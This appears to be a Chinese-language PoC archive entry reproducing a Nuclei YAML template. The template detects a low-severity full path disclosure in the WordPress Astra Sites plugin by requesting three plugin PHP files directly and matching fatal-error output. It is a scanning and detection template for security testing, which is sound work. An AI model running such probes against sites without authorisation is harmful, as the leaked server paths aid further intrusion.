---
title: 'wp-astra-sites-fpd: WordPress Astra Sites - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress Astra Sites
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-sites-fpd.yaml
biupoc_url: https://poc.biu.life/ti/DI5B6M4GMKftTjeNPv7oBaTRwIA2z3sOP7Z7FpbBnQy9KBrK-T1zM1oQqfbdKcyhoYfUqleAIl89fx4gWiqKY4Vvb-paNOoE1iQmVdsiLsQmif0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-sites-fpd.yaml
- https://s4e.io/tools/wordpress-astra-full-path-disclosure-scanner
- https://s4e.io/tools/wordpress-astra-sites-full-path-disclosure-scanner
- https://cve.imfht.com/poc_detail/cec234e53ec7aa9554501e4beb05cc333376594e?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-astra-sites-fpd: WordPress Astra Sites - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DI5B6M4GMKftTjeNPv7oBaTRwIA2z3sOP7Z7FpbBnQy9KBrK-T1zM1oQqfbdKcyhoYfUqleAIl89fx4gWiqKY4Vvb-paNOoE1iQmVdsiLsQmif0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Astra Sites
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Starter Templates plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-astra-sites-fpd

info:
  name: WordPress Astra Sites - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress Starter Templates plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/astra-sites/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: astra-sites
    framework: wordpress
    fofa-query: body="/wp-content/plugins/astra-sites/"
  tags: wp,wordpress,wp-plugin,fpd,astra-sites,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/astra-sites/inc/classes/class-astra-sites.php"
      - "{{BaseURL}}/wp-content/plugins/astra-sites/inc/classes/class-astra-sites-importer.php"
      - "{{BaseURL}}/wp-content/plugins/astra-sites/inc/lib/starter-templates-importer/starter-templates-importer.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "plugins/astra-sites"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ce70ca8f35e3158e4323310ccaa875f188b3c4256866152a4aa0f0e0cacbe3cd02203afb96d85d713d8aed03190f17e587c3c733997c619502b2615cb375894f6195:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-astra-sites-fpd-wordpress-astra-sites-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-astra-sites-fpd-wordpress-astra-sites-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-astra-sites-fpd.yaml
- https://s4e.io/tools/wordpress-astra-full-path-disclosure-scanner
- https://s4e.io/tools/wordpress-astra-sites-full-path-disclosure-scanner
- https://cve.imfht.com/poc_detail/cec234e53ec7aa9554501e4beb05cc333376594e?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
